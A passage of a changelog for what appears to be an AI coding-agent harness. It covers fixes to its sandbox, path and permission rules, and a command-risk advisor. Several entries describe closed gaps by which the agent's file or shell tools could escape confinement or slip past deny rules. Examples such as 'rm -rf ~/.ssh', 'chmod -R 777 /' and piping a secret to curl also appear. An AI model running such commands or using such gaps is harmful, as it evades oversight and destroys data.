  read the input`, dropped every line after it, and named none of them. The line is now taken with
  `U+FFFD` where the bytes were not text, and a note names it.
- **A headless run that reaches its spend ceiling still reads its commands.** It stopped reading
  altogether, so the `/spend N` the stop recommends, and the `/spend 0` RUNNING.md calls the way
  back, were dropped with the rest of the script. Commands now run; a message is passed over
  unsent, and said to be once.
- **A stop that lands as a turn ends no longer swallows the next one.** The kernel keeps an
  interrupt on a resting session for the next step, so a stop asked for after the turn had ended
  but before the program heard it had - the ceiling does this whenever the response that crosses it
  is the turn's last, and `esc` can - left the next message in the context with no turn and nothing
  said. The next turn now spends it first.
- **The spend total is honest about what it could not count.** A response cut off mid-answer was
  taken as an endpoint that reports no usage, which said "only a deadline can stop this session"
  about one that reports it on every other response, and said it once, so a later silent endpoint
  went unmentioned. A usage with neither figure in it counted as nothing and said nothing, one with
  only one of them said nothing either, and the two figures were added with a `+` that wraps in a
  release build. An unfinished stream is now exempt like an interrupted one, an empty usage is no
  usage, half of one is said once, and the sum saturates.
- **A `--deadline` too large to add to the clock is no deadline**, where it panicked before the
  first line was read and left no record.
- **`--deadline 0` is no deadline**, as `0` already was for `--spend` and `--requests`. It was a
  deadline already passed, which raced the first line: a request sent and interrupted at once, or
  the line never read.
- **`shell` puts a command's standard error before its standard output.** An output limit cuts
  from the end, so a command that printed past the limit and then failed lost the line saying why:
  the model read `exit: 1` over a cut listing and said the command had written no errors. The
  output is the part a limit takes now, and the whole of it is still in the archive.
- **A refusal naming a relative path is not blamed on the confinement for the wrong path.** The
  note picking paths out of a permission error trimmed a `.` from the front of each, so `./build.sh`
  with no execute bit came back as `/build.sh is outside what this session reaches`, and a model
  offered to open `/build.sh`. A relative path is now judged from the working directory and named
  as written: `./build.sh` gets no note, and a refused `../escape.txt` is named as that.
- **A command `shell` cannot start is answered with the reason, not the command.** The answer
  quoted the whole command before saying why it failed, so one too long to start came back as
  the output limit's worth of the command and never reached `Argument list too long`. It now says
  the reason alone, and for that one to write the command to a file and run the file.
- **A line of a command's output past 8 MiB keeps its start.** One line over what a stream keeps
  was dropped whole, so `tr` over a large file came back as an empty standard output under a count
  of bytes "more" than nothing. The start of the line is kept now, up to the ceiling, as `fs read`
  does, and the count is of what went after it.
- **A command stopped by `--deadline` is not said to have been stopped by the person.** Every
  stopped command was "stopped before it finished, at the request of the person you are working
  with", whatever interrupted the turn; it now says it was stopped when the turn was interrupted.
- **`shell`'s description says a command reading its input reads end-of-file.** It said such a
  command waits for ever, and a command's standard input is `/dev/null`: `read` and `cat` return at
  once.
- **Git is not killed by a configuration named in `GIT_CONFIG_GLOBAL`.** A path already in the
  environment was taken on trust, so one outside the reach came back `fatal: unknown error occurred
  while reading the configuration files` and every git command in the session was dead - which is
  what `RUNNING.md` says a confined command is never left with. A path the variable names is now
  judged like any other configuration and overridden when it is out of reach, and left as it is
  where it is readable.
- **Two `fs edit`s of one file in a parallel batch both land.** Each read the file, changed it and
  renamed the result over it, so the second kept only its own change while both answered that
  they had replaced one occurrence. A `write` or an `edit` now holds the file, by the path it
  resolves to, from the read through the rename.
- **`fs write` to a file allowed on its own writes it where it is.** Under
  `--sandbox-allow notes.txt` it made its new file in the directory beside it and renamed that
  over it, writing in a directory the session was never given - and a process killed in between
  left the new file there, outside the reach. The shell under Landlock could not.
- **`fs write` into a directory that is not there names the directory.** It answered with the
  system's `No such file or directory` about the file. It now says which directory is missing,
  that `fs` makes none, and to make it with `shell` - or, where `shell` is refused, to write where
  a directory is or say which one is needed.
- **`fs read` of a system file says `shell` reads it.** The system directories are in the shell's
  reach and not in `fs`'s, and the refusal sent the model to ask for `/etc/passwd` to be opened up -
  a file it could already `cat`. It now says the path will be refused again and to read it
  through `shell`, unless `shell` is refused too.
- **A served session out of file descriptors says so once.** The listener stays readable while a
  connection it cannot take waits, so the loop failed to accept as fast as it could turn and said
  so each time - to every client, and into every projection handed out afterwards. A failure is
  now said once, and the listener is tried again a second apart until a connection arrives.
- **A command still waiting when a served session ends no longer costs its connection
  `session.finished`.** The connection wrote the command's refusal and closed without the last
  read of the log, so `/quit` and then another line, typed together, left `--connect` reading a
  dropped socket and reattaching for a minute to a session that had ended. A refused reattach
  during the ending sends the rest of the log too.
- **A client that resumes is told the model and the network questions waiting.** Both are said
  only when they change and a resume carries no projection, so `--connect` coming back after a
  drop never heard of a command that had reached for the network meanwhile, and its `y` went to
  the model as a message. A resume is now sent `model` and `reaching` ahead of its answer, and
  `--connect` names the model only where it changed.
- **`--connect` no longer carries on into another session at the same address.** A host
  restarted under it refused the resume and the client attached afresh, so its stdout went on
  with the new session's records under the old one's and nothing between them. It now stops at
  the refusal with an error naming the session it was following and saying to run it again, and a
  session that ends - by `/quit` or `/restart` - is said to have ended.
- **`--connect` exits `1` when the last turn failed**, as `--headless` does. It left with `0`
  whatever happened, so a script piping a question into a session whose model could not be
  reached read a success.
- **A served session refuses a blank line.** `--connect` and `--headless` drop one, and the
  session trusted every client to, so an empty or all-space `submit` from any other went into the
  context as a message and started a turn on it. It is now answered with a `failed` saying nothing
  was sent.
- **A provider's figure wider than half of `i64` no longer wraps the next-request estimate.**
  `App::anchored` did the arithmetic in `i64`, so an endpoint reporting `prompt_tokens: u64::MAX`
  put every figure in the sum through the cast negative and the answer came back as a number that
  had wrapped. The sum is saturating now, and is the provider's own number rather than one
  computed from it.

## [0.15.1] - 2026-09-24

### security

- **A server rule naming no server this run starts is refused.** `--deny-server filess` beside
  `--mcp files=…` matched nothing, and `files` was left to the question - which a headless run
  with `--on-ask allow` answers yes - under a rule that read as given. An `--allow-server` naming
  no server is refused the same way, as a rule about a domain no tool declares already is.
- **A `--sandbox-read` path inside a writable one is refused, rather than drawn as read-only and
  written to.** Landlock only adds to what a process may do and `fs` checked the writable roots
  first, so a read-only path inside the working directory could be written by both tools while
  every screen called it read-only.
- **A session named with a path is refused.** The name is the stem the record and `/save DIR/`
  write under, and a resumed snapshot whose name was `../../escaped` had its log and snapshot
  written outside the private directory they belong in.

- **A chain of links too long to follow is refused by `fs`, not taken for a file to be made.**
  The path check follows links up to a bound, and a chain dangling past it had its last link read
  as a file about to be created in the directory it sits in - allowed, and then followed out of
  the directory by the open, on a platform with no `openat2` to stop it there (macOS, Windows, and
  Linux older than 5.6).

### added

- **`Careful::offers`**: what one of the session's own tools declares, so that a call to it naming
  no operation is refused saying so. `wiring` tells it about every tool a session starts with.
- **`mcp::reinstall`**: the tools of servers that are already running, installed into another
  kernel under the rule `attach` holds, with a sentence for each server left out.
- **`wiring::Flagged`**: where a provider was pointed when the session began, and `restore` to put
  it back - for a loop of its own that relaunches a session with `Setup::relaunch`.

### fixed

- **A call whose arguments are a level too deep is read as the call.** `{"call": {"item":
  {"action": "read", ...}}}` named no operation as written, so it was judged against everything
  the tool does and refused, or told `action` was missing; a model that wrote every call that way
  spent whole sessions refused. A wrapper whose one entry is an object naming an `action` is read
  through, by the rules and by the tool alike, as a wrapper written as text already was.
- **A call refused by a rule because it named no operation is told so.** A call whose `action`
  could not be read declares everything its tool does, so `--deny fs:write` refused a call that
  meant to read, and the model was told only that a standing rule refused it - and retried the
  same call. The refusal now says first that the call named no operation, and what it held
  instead, so arguments one level too deep read as the mistake they are.
- **The context tab with `f` on projects the context once a frame.** It built the request a second
  time to decide which rows to list, beside the one the frame had already built for the rest of
  the screen.
- **`/restart` leaves out an MCP server whose tools would take another tool's identifier, and says
  so**, as starting the run refuses it. The servers' tools went back into the new kernel one after
  another, and a server whose list had changed since the run began could displace another's tool
  without a word.
- **A message sent into a turn that fails, or into a `/step` that comes to rest, goes into the
  context when it ends.** It stayed waiting, so the next message sent ran first and the waiting
  one went in after that turn, or never.
- **`--connect` asks a question again when its answer went down with the connection**, instead of
  forgetting it and leaving the session waiting on an answer the client could no longer give.
- **A `shell` call dropped before its command ends removes the command's temporary directory**, as
  it already killed the command's process group. It was left behind with whatever the command
  wrote there.
- **A confined command whose temporary directory could not be made is given no `TMPDIR`**, as
  documented, rather than the directory it could not be made in.
- **An `undo` of several steps can walk past a pin it put back itself.** Which pins were the
  model's was read once before the walk, so walking back a `pin` and the `restore` after it
  stopped halfway, left the item pinned, and called the model's own pin the person's.
- **`context` with `look` and a `select` marks what it cannot price.** The rows a selector matched
  showed an image as costing nothing, with no `+` and no word that the total was a floor, where the
  full listing said both.
- **`mcp::attach` installs nothing until every server has answered.** A name collision was refused
  only after the second server's tools had replaced the first's, and a spec that failed part way
  left the earlier servers' tools registered while their servers went with the `Err`.
- **A streamed fragment no longer copies the whole context list to find the item its line
  follows.** Only a fragment that starts a new line asks, and it reads the last identifier in
  place.
- **A search open on the context tab no longer matches every item on every frame.** Each frame
  made the whole text of every item and matched it again, which in a long session redrawn several
  times a second during a turn cost more than the rest of the frame. What a query said about an
  item is kept until the query or the item changes.
- **A key on the context tab no longer filters the whole context again.** Every key recomputed the
  rows the frame had just drawn, which with a search open doubled what a key cost in a long
  session. The first key after a frame counts rows in what that frame drew.
- **A long chat stops copying every answer into every frame.** The answers kept from one frame to
  the next were copied whole into each frame and all but a screenful thrown away, which cost more
  than drawing the rest of the chat. A frame now points at the answers it keeps and makes lines
  only of the rows on screen.
- **`context request` sizes a message by what it sends.** The `bytes` column counted the text a
  message said, so a turn that only called a tool read as `0` however large its arguments, its
  thinking was not counted, and a picture was as long as its name. It now counts the content, the
  calls and the reasoning, as the token count beside it does.
- **A `shell` command that leaves something running on its standard output still answers.**
  `sleep 60 & echo started` held the call for a minute, and a server started with `&` held it
  until somebody pressed escape: the output was read to its end, and a background job keeps it
  open. A quiet moment after the command itself has ended is now the end of what it said, and the
  result says the output was still open.
- **A local advisor slow to load is waited for rather than closed.** The warm-up ran under the
  thirty seconds one question may take, so an engine that needed longer to load its checkpoint was
  closed before its first question and stayed closed for the session. The warm-up now has ten
  minutes; a question asked meanwhile waits a question's thirty seconds for its turn and goes
  unrated if it does not get one, leaving the advisor open. Dropping the advisor mid-load lets go
  of the engine at once.
- **`log` refuses an `action` that is not text, and a `kinds` entry that is not a name.** The
  first was read as a bare `read`, and the second was dropped, which narrowed the filter to the
  names left beside it.
- **`fs` and `shell` refuse an argument of the wrong kind rather than guess.** A `grep` or `glob`
  whose `path` was not text searched the working directory, a `grep` whose `glob` was not text
  searched every file, and a `shell` call whose `action` was not text ran its command.
- **`fork ask` refuses to leave out an item that is not there.** It asked the copy with the whole
  context and paid for the request, as though it had been an ablation.
- **`log` does not give an item that never existed a history.** Asked about an id the session has
  never held, it said the item was already in the context before the log began; it says there is
  no such item.
- **The `context` tool's counts and search say what the context holds.** `look` counted as going
  into the next request every item in a state that sends, including ones the projector repairs
  away, where the table under it said otherwise. `search` read an item's text and not what a turn
  thought or called a tool with, so it answered "no line says it" about an argument the model
  had passed. And `revise` to the words an item already had reported a rewrite, and journalled one
  for `undo`, though nothing had changed.
- **A served session leaving takes away only its own socket.** It removed whatever file was at the
  path it had bound, so a socket removed by hand and bound again by a second session was taken
  away when the first one left.
- **`--connect` answers each question once.** An answer typed at the client left the question at
  the front of its queue until the record saying it was decided came back, so a second `y` typed
  before then answered the same question again, was refused, and left the next one unanswered.
- **`/load` waits for calls set aside to be run or cancelled.** It was refused only while a turn
  ran or a question waited, so after `/step` had left calls in `Ready` it loaded, archived the turn
  that asked for them, and the next step ran them against the loaded context.
- **An interrupt holds, and one with nothing running is not saved up.** A `/spend` lowered under
  what a turn had already spent stopped nothing, and the turn went on to its next request. An
  interrupt sent while nothing was running - a client's ctrl+c between turns - stayed set, and the
  next message's turn spent it and ended without asking anything. And a stop that landed while a
  turn's answered questions were being carried on was undone by carrying them on.
- **`--spend 0` is no ceiling, as `/spend 0` is.** It was a ceiling of nothing, reached before
  the first request, so a session given it refused every turn - headless, it read no lines and
  ended without saying why. The settings file's `spend` is read the same way.
- **Two MCP servers whose tools would share names are refused at startup.** The second quietly
  replaced the first one's tools - two `npx` lines with no `name=` are both named `npx` - though
  the bridge reports what an install replaced. It is refused like a failed handshake, and the
  error says to name each server.
- **A score the advisor gave with no confidence is not a rating.** It was drawn with a
  confidence of nothing - "NaN% sure" in the panel, and a rating a remote client could not read -
  where the comment beside it said a score and its confidence come together or not at all. It is
  a command left unrated, with the reason where the rating would be.
- **A local advisor's standard error is read for as long as it runs, whatever it writes.** The
  drain read whole lines, so one that was not UTF-8 stopped it for good - after which nothing read
  the pipe and the engine would block on it once it filled - and one with no newline was held
  whole before it was cut. It reads bytes now, keeps the start of each line, and makes them text
  afterwards, as the MCP bridge's drain does.
- **`--connect` skips a blank line and trims the rest, as `--headless` does.** A blank line was
  sent as a message and answered, and `  /help` was a message rather than a command.
- **`shell` holds output that is not text to its ceiling as it is kept.** A byte that is not
  UTF-8 is kept as the three bytes of `�`, and both streams were measured by the bytes that
  arrived, so a line of standard output just under the 8 MiB ceiling, or standard error up to
  it, came back at nearly three times it.
- **A client's `/compact` is taken and said, as it is headless.** It left the proposal standing
  as a question no client could see or answer, and a served session with no screen had nobody
  who could, so every later `/compact` was refused as already waiting. The list goes out in the
  session's voice and the pass is taken, which is what the guide says a remote `/compact` does.
- **`context` and `log` read `"true"` in quotes as true.** `pin` on a note and `whole` on
  `context`'s `look` and on `log` were read as booleans only, so a quoted `"true"` - which the
  `fs` tools take - left a note unpinned or answered with a sample, and nothing said the
  argument had been passed over. They are read as `fs` reads them, and a value that is neither
  word is refused.
- **A change of model says again what it says once about an endpoint.** That a model is charged
  for reasoning it does not send back, and that an endpoint reports no usage under a spend
  ceiling, are said once, and were never said again after `/model` or `/provider` - so the
  second of two such endpoints went unremarked.
- **The screen is drawn when something changed, not on every tick.** An idle session redrew
  the whole chat eight times a second, and a streamed answer got a frame per fragment, so a
  stream arriving faster than frames fell behind and lost events to the live view. A frame now
  follows a key, an event - with whatever else is queued behind it - or an outcome; a tick
  draws only for the busy line's clock, an open question, a notice, or once a second.
- **A long chat stops redrawing every answer it holds on every frame.** The chat rendered every
  model answer's markdown, tables and highlighted code again on each frame, a keystroke or a
  streamed fragment included, which in a session of a few thousand items took longer than the
  frame. An answer is drawn once for the width it is shown at and kept while it is on the chat.
- **A chat past 65,535 rows still shows its end.** The scroll offset went to the terminal
  library as a 16-bit number, which wraps, so a long enough session following its newest line
  showed rows from near its beginning. The chat, the trace, a question's arguments and the
  overlays hand over only the rows that fit.
- **The `context` tool's warning after a batch is put away no longer calls it pruning.** The
  line pointing at `note` said a note is written "where pruning cannot reach it", which is the
  word for a move the tool took away; it says the note is an item of its own that the move does
  not touch. The `sending_only` field's doc names everything the filter leaves out.
- **`/continue` after a turn the model ended says there is nothing to continue.** It started a
  turn from wherever the runtime rested, and after a clean end that is a request with nothing new
  at the end of it: the model answered the same question again, for a request, and some endpoints
  refuse a request that ends on a model turn. A turn that ran out of room or was cut short still
  carries on.

- **Headless, one answer starts on a line of its own.** A new answer's first fragment was written
  straight after the last one, whose final sentence usually has no newline after it.

- **The compactor keeps a tool result the model has not been shown yet, while the request fits.**
  It took the results after the model's last turn for the threshold like any other, so a search
  that fitted the limit was elided on its way in and the model ran it again for a marker - eight
  times in one live session. Those results now go only where the request would not fit the limit
  without them, and after everything already read.

- **A turn recorded as ordered blocks reads on the chat in its own order.** The chat drew every
  thought, then every sentence, then every call - right for a turn with one of each, and wrong for
  the interleaved turns `--gemini` exists to keep, which read as something that did not happen.

- **A `--connect` client writes out the records of its last command before it leaves.** A reply
  carries `busy`, and a client whose input has closed leaves on `busy: false` - and the reply was
  written ahead of the records the command had just made, so `/note` piped in was answered and
  the client gone before its `context.added` arrived. Replies now wait for the records, as the
  message saying a turn is over already did. A resume is held to the same rule: what it missed
  now arrives before the answer saying whether the session is busy.

- **`/restart` goes back to the model and the address the flags named.** The restart carries the
  provider over, and `/model` and `/provider` switch it in place, so a new session came up on the
  old one's switch - where it is documented to go back to the flags, the model among them.

- **A file given to `--sandbox-allow` or `--sandbox-read` on its own opens through `fs`.** The
  confined open is held beneath the root it was allowed under and opened that root as a
  directory, so a file allowed on its own was allowed and then refused with "Not a directory" -
  where the shell, under Landlock, read it. The directory it is in is held instead, which is where
  every platform without `openat2` already opened it from.

- **What a person reads headless, or through `--connect`, carries no control characters but the
  newline and the tab.** The model's words, a provider's error and an item's content went to
  stderr as they came, so an escape sequence among them - read by the model out of a file, say -
  was the terminal's to act on: set the clipboard, clear the screen, retitle the window, overwrite
  a line with one that looks like this program's. The screen never had the problem, because the
  drawing library drops them, and both writers now drop the same ones.

- **A chord is not its letter.** A key with `ctrl` or `alt` held reached the panels as the letter
  it carries, so readline's `ctrl+a` pressed at a focused question answered *always* and wrote the
  standing rule, `ctrl+y` allowed the call, and the same chords reached the permissions tab's
  letters. On the panels whose keys are letters, a chord nothing else takes now does nothing.

- **A path rule of `.` or `..` is refused where it is given.** A rule without a slash is about a
  path's last name, and none is ever either, so `--deny ..` was taken and refused nothing. `../`,
  a directory rule, matches every path that climbs out and is kept.

- **`--deny mcp:call` and `--deny mcp` hold against `--allow-server`.** A server this program
  spawned is judged by its name in place of `mcp:call`, so that `--allow-server files` grants what
  it says without a second flag - and the substitution dropped a refusal of `mcp:call` along with
  its question, so every tool the server had ran. A refusal is now still consulted, and the
  permissions tab and `setup` say it covers the server's tools.

- **`shell` holds output with no newlines to its ceiling while reading it.** The 8 MiB ceiling was
  checked when a read returned, and a read of a line that never ends returned only when the
  heartbeat stopped it: two gigabytes of zeros held hundreds of megabytes before the check could
  run. Each read now stops one byte past the ceiling.

- **`--advise` shows the advisor the command where its questions say it is.** Every shell call
  arrives as `{"call": {"action": "run", "cmd": ...}}`, and the state sent carried it that way, at
  `arguments.call.cmd`, while every question names `cmd` and the probe in
  `contrib/laya_advisor.py` - which the temperatures are fitted with - puts it at `arguments.cmd`.
  The state now carries what is inside the wrapper, as the panel reads it.

- **A refusal asked to be remembered is refused, rather than written down as an allow.**
  `App::decide` with `remember` on wrote every subject the policy consulted as allowed, whatever
  the answer - so a `decide` over the socket that said `deny` and `remember` installed the rules
  that let the call through, and the sweep behind it allowed the next one. No client in this
  repository sends that; the protocol took it. It is now answered `failed`, and a standing refusal
  is a rule, on the permissions tab or `--deny`.

- **An interrupted response no longer says the endpoint reports no usage.** A stream cut short by
  ctrl+c, `--deadline` or a signal never reaches the chunk its figures ride on, and under a
  `--spend` ceiling that was read as an endpoint reporting nothing - so a session against one that
  reports usage on every other response was told that only a deadline could stop it now.

- **The `context` tool says when a figure is a floor.** A picture or a document is counted as
  nothing by a counter that cannot price it, and the context tab and `/budget` said so while the
  model's own `budget` and `look` did not - so a context carrying a screenshot read to the model as
  a small one. `budget` now says every figure is a floor, `look` marks such a row with the `+` the
  tab uses, and one item read back says how many pieces of it nothing here can price.

- **A `/model` or `/provider` on a script's last line is in the record.** The line after a switch
  is what waited for it, and at the end of the input there is none: the session was ended and
  written while the switch was still asking the endpoint, and the change never reached the record.
  The way out now waits for it, under the same five-second bound as a running turn.

- **`/tools toggle` is a word.** `/tools togglefs` toggled `fs`, and `/tools toggleable` went
  looking for a tool called `able`; a verb run into its argument is now answered with how the
  command is written.

- **`g` then `k` on the trace no longer goes round.** `g` parks the scroll at the top of its range
  for the frame to clamp, and a client reading keys faster than it draws went past it: a panic in
  a debug build.

## [0.15.0] - 2026-09-23

### breaking

- **`--advise` rates commands and decides nothing, and it is `shell-advisor`'s.** The advisor was
  asked about every call the rules were going to allow, and could refuse it or turn it into a
  question: a `setup` call in a session started with `--allow setup` went to a person, and
  answering `always` added a `setup:policy` row that changed nothing. An `allow` is the user's
  decision, so nothing reopens it now - what the rules allow runs unasked and nothing about it is
  sent. The advisor is asked only where each shell command a question is about lands on the
  rubric, which is drawn in the question. Feature `advise` is the System One client alone and no
  longer adds `--advise`; `shell-advisor` does. `Advised::said` is gone with the sentences it
  returned.

- **`remote::Serving::last` takes the `Serving` and hands back a future to await.** It says the
  last lines, as before, and the future is the session waiting up to two seconds for its
  connections to write what they still owe and close. A loop of its own that ends a served
  session calls `serving.last(&app).await` where it called `serving.last(&app)`.

- **`introspect::install` hands back an `introspect::Installed`**, and `App::introspect` holds
  one, where both were an `Arc<Kernel>`. It keeps the same handle the tools reach the kernel
  through, and `Installed::forked` says what forks have been charged, for the spend ceiling to
  count. A caller that held the value to keep the tools alive holds it the same way.

### added

- **A command the advisor could not rate says so.** Where the rating would be, the question says
  `the advisor could not rate this` and why, on the screen and in a projection's new `unrated`
  list for a client to draw. The failure is not random: the advisor's endpoints sit behind a
  firewall that refuses requests by what is in them, and what it refuses - `/etc/shadow`, a secret
  piped to `curl` - is the command a colour is most for, which drew no line at all and read as one
  nobody had anything to say about. `Advised::why_unrated` and `App::why_unrated` answer it, and
  the browser page draws it.

- **The readme shows the program.** Two screenshots, of the chat and context tabs, are woven into
  what it says about the tools a session manages itself with. They are linked by address and kept
  out of the published crate.

- **`sandbox::confines_unix_sockets`** answers whether this kernel refuses a confined command a
  connection to a unix socket outside what it may write. Landlock grew the right for it in ABI 9,
  which is Linux 7.1, and below that there is none to ask for. It is a question rather than an
  assumption because handling a right the kernel does not have costs the whole ruleset its `Full`
  status, and a sandbox that calls itself partially enforced over a right it was never going to
  enforce is worse than one that says what it does.

- **A question about every operation a tool has says why it is.** A call that names no operation
  declares all of them, which is the strictest reading of a call nobody can place and the right
  one - but nothing said so, and a session started with `--allow fs:read` was then asked about
  `fs:write` with no way to see that its rule and the call could never meet. The permission panel
  and a headless run now say which it is: a call that named nothing, or one that named something
  the tool does not do, and what a rule that would have answered looks like. `App::widened`
  answers it for a client of its own.

- **A release attaches a Mac binary as well.** `aarch64-apple-darwin`, built on `macos-latest`,
  which is that runner's own host - so it is a second entry in the matrix rather than anything
  cross-compiled. It is **unsigned**: Gatekeeper quarantines a download and the first run is
  refused until `xattr -d com.apple.quarantine kamchatka`, which is what a paid Apple Developer
  account would fix and there is not one. It runs the shell unconfined, as any `kamchatka` off
  Linux does.

### changed

- Requires `nachalnik` 0.7, `nachalnik-mcp` 0.7 and `nachalnik-providers` 0.6. The runtime's
  `undo` and `redo` answer a `Result`, which is how `u` and `U` learn a turn is under way;
  `record_rule` and `provider_changed` are how the rules and the switches reach the record;
  `Snapshot::problems` is what `-r` and `/load` check a snapshot with; and the local advisor
  renders its request with `system1::render`.

- **The rubric draws its line at the working directory.** The middle level was "leaves something
  changed that could be put back", and nearly everything could be: `chmod -R 777 /`, a global
  `npm install`, `git config --global` and an edit to `~/.bashrc` were all drawn yellow beside
  `cargo build`. Yellow is now a change to files inside the working directory, the way git or a
  rebuild could undo, and red is anything outside it - system files, permissions, the home
  directory, the machine, another account, a remote service - as well as what cannot be got back
  and what is sent off the machine. The bottom level names reading, listing, searching and
  changing directory, so a `cd` is no longer one answer away from yellow. The destructive claim
  asked beside the rubric draws the same line, and the panel's band names say it.

- **What a tool keeps of one call has a ceiling: 8 MiB, `tools::KEPT`.** The output limit decides
  what the model is shown and the whole is archived beside it, so the whole was whatever arrived -
  a `yes` nobody stopped grew the process, the archive and every save after it without end, and so
  did the chat tab showing it stream in. Past the ceiling `shell` goes on reading each stream to
  its end and lets it go, a line that never ends included, and the result says how many bytes
  went under the status line, where no output limit cuts it; `fs` refuses a file past it with a
  sentence pointing at `grep` and at `head`, `tail` and `sed -n`.

- **A command the model runs is not handed this program's keys.** `KAMCHATKA_API_KEY`,
  `OPENROUTER_API_KEY`, `OPENAI_API_KEY`, `KAMCHATKA_SYSTEM1_API_KEY` and `TYPESAFE_API_KEY` are
  taken out of the `shell` tool's environment, confined or not, so `printenv` no longer puts the
  key paying for the session into the context, the request and the record. The list is
  `endpoint::KEYS`. An MCP server and a local advisor still inherit them: each is a program the
  person chose, running unconfined, and a server with an API of its own may read one of these
  names for it. A command that needs one of these names is handed it on purpose, in a file it
  reads, rather than inheriting the session's.

- **`tests/remote.rs` is `tests/remote/`**, the way `tests/screen/` and `tests/introspect/`
  already are: one binary named for the directory, `main.rs` holding what every file in it reaches
  for - a served session, the `Peer` that speaks the protocol by hand, the two tools that answer
  slowly - and a file for each thing it is about, along the seams its section banners already
  drew. Not one test changed.

- **The sandbox suite is two: `tests/sandbox.rs` for what needs a process, `tests/boundary.rs` for
  what does not.** The first is `#![cfg(target_os = "linux")]`, as it was; the second is
  `#![cfg(unix)]`, and holds the six tests that never spawn anything - which paths `Reach` admits,
  what a refusal names, the `~` refused in words rather than expanded, what a confinement travels
  as on a command line, what the scratch directory may be made through, and which errors
  `Sandbox::note_for` will claim. All six were behind the Linux gate because the file was, so the
  `macos-latest` column in CI passed without running any of them. Nothing moved in `src`.

- The docs say that `tools::Careful::new` asks about everything rather than allowing reads, that
  an MCP tool is judged as its server where it declares `mcp:call`, that `config::Settings` has
  two keys with no argument behind them, `border` and `tools`, and that a file `attach` has no
  name for is read as text and refused if it is not text.

### fixed

- **The empty permissions tab says which answer puts a row there.** It named `a` and `n`, and only
  `a` records anything; `y` and `n` answer the one call. It also said the path rules bind `read`,
  `write` and `edit`, where they bind every `fs` operation handed a path, `grep` and `glob`
  included.

- **A chain's destructive link is underlined when the whole command reads as destructive too.**
  The fold kept the first reading to reach the worst band, and the whole command's comes first, so
  a tie - which is what `cargo build && rm -rf ~/.ssh` is, since a destructive link makes the whole
  read as destructive - pointed at nothing. The stage is kept on that tie now, and the whole
  command only where no stage reaches its band.

- **A running turn says `esc stops it` once.** The chat tab said it in its footer and on the
  status line beneath; the status line is on every tab, so it says it there alone.

- **`up` in an empty prompt scrolls when there is nothing to put back.** It recalls the last
  message, and before one had been sent it did nothing at all - the one prompt from which the key
  that scrolls at the top of any other did not. It scrolls there now.

- **`log` refuses an `ids` entry that is not an item number.** It kept the numbers it could read
  and dropped the rest, so `ids: [12, -1]` answered as a filter on item 12 alone; only a list with
  no number in it at all was refused. It reads `ids` the way `context` does now, refusing the call
  and naming the entry.

- **A client that ends a served session is told it did.** The connections were tasks nobody
  waited for, so a host that exited on a `/quit` could take the answer to it and `session.finished`
  with it. The client that typed `/quit` read the closed socket as a drop and went looking for a
  session that was gone. The session now waits for its connections before it returns.

- **A client whose session has gone gives up on it.** An attempt that could not connect counted as
  a connection the session had answered on, and that starts the waits again - so a `--connect`
  whose session had exited tried every quarter of a second for as long as it ran and never reached
  the minute it gives up after.

- **Every rule the permissions decide by is in the record.** A rule from `--allow`, `--deny` or a
  settings file, one set on the permissions tab, and one an answer of "always" made - from the
  screen or a client - went into the policy's table and nowhere else, so every call it let through
  was recorded as allowed by the policy in force and nothing said which rule, or when it appeared.
  Each is a `policy.ruled` now, the last tied to the question it answered; so is the network opened
  for one call, which the decision alone did not say.

- **A `/model` or `/provider` switch is in the record.** Both switch the provider the kernel
  already holds in place, so `model.changed` was never emitted after the first pick: the session
  talked to another model and the log, a `/save` and a resume from it could not say when. Each
  tells the kernel once the switch is done (`Kernel::provider_changed`).

- **A great many refused paths are accounted for in a moment.** `Sandbox::note_for` compared every
  path in a command's standard error against every one kept so far, each costing a dozen
  `canonicalize` calls, before keeping three - minutes of work on a large standard error, after the
  command had ended, with nothing to interrupt it. It stops at the three it names.

- **A path rule matches every name that opens its file.** Rules were compared byte for byte, so
  on macOS and Windows `fs read .ENV` opened `.env` without the question `.env*` asks, and on
  Windows `key.pem.` and `key.pem::$DATA` opened `key.pem` past `*.pem`. Names are compared as the
  filesystem here compares them: case-blind on macOS and Windows, and on Windows without trailing
  dots and spaces or a stream. Linux is unchanged, since a name differing in case is a different
  file there and folding would widen an `allow`.

- **A rule nothing is judged under is refused where it is given.** `--deny shell` parsed as a
  domain called `shell`, and the shell is judged as `exec:run`, so it refused nothing - and a run
  with `--on-ask allow` ran every command unasked under it. A rule naming one of this program's
  tools says what the tool is judged as; one naming an operation or a domain no call can be judged
  under says what there is.

- **A path that climbs out of a directory that is not there is refused.** `nope/../../../x` kept
  its `..`s through resolution, since what does not exist is not resolved, and a comparison by
  components found the working directory at its front. On Linux the open refused it anyway; where
  that open is an ordinary one, creating `nope` in between was a way out.

- **`-r` and `/load` refuse a snapshot the runtime would have to repair**, and say what is wrong
  with it (`nachalnik::Snapshot::problems`). A session carried on from a record that had to be
  changed to be read is one whose record no longer says what happened.

- **`u` and `U` say why they did nothing while a turn is under way.** The runtime refuses an undo
  while a turn holds calls, and the context pane says so rather than that there is nothing to
  undo.

- **A pipe is refused by the file tools rather than waited on.** Opening one blocks until somebody
  writes to it, and the open is not where an interrupt reaches, so `mkfifo p` and `fs read p` - or
  `grep` over a directory holding it - was a turn nobody could stop. Anything that is not a regular
  file is refused with a sentence; on Linux the open does not block either, and what it opened is
  looked at again. The walks skip such entries, and links to them.

- **A session asked to end from outside is recorded.** `SIGTERM` and `SIGHUP` - a closed terminal,
  an ssh drop, `timeout`, `docker stop` - were left to their default, which ended the process with
  no `session.finished` and no record, and a `shell` command, in a process group of its own, went
  on running after the agent. All three loops now take either as `/quit` (`stopping::Terminated`,
  and `Headless::leaves_when_terminated` for a loop of the library's), and a `shell` call dropped
  before its command ends kills the command's group.

- **A loop left on an error stops and waits for its turn too.** The headless loop returned on a
  prose write that failed - `… | head` - with the turn still running, and the drawn one on a
  terminal that stopped answering; both now go through `App::wait_for_turn` on the way out, as
  `/quit` does. Only a second `ctrl+c` still leaves at once.

- **The record is written before anything is said about it.** The closing lines were printed with
  the macros that panic on a failed write, and before the record: a run with nobody left reading
  either stream panicked and wrote nothing. The record comes first, and the lines are written
  without panicking.

- **`/save` writes a pair that agrees, and leaves the last one alone if it cannot finish.** Both
  files were truncated and rewritten in place, so a second `/save good` that ran out of room
  destroyed the checkpoint it was replacing, and the log and the snapshot were read at different
  moments. The snapshot is taken first and the log written only up to the record it names, and each
  file is written beside itself, flushed, and renamed over once both are whole. A record that fails
  to render is an error rather than a line left out, and a record that cannot be written says why
  rather than that no unused name was found.

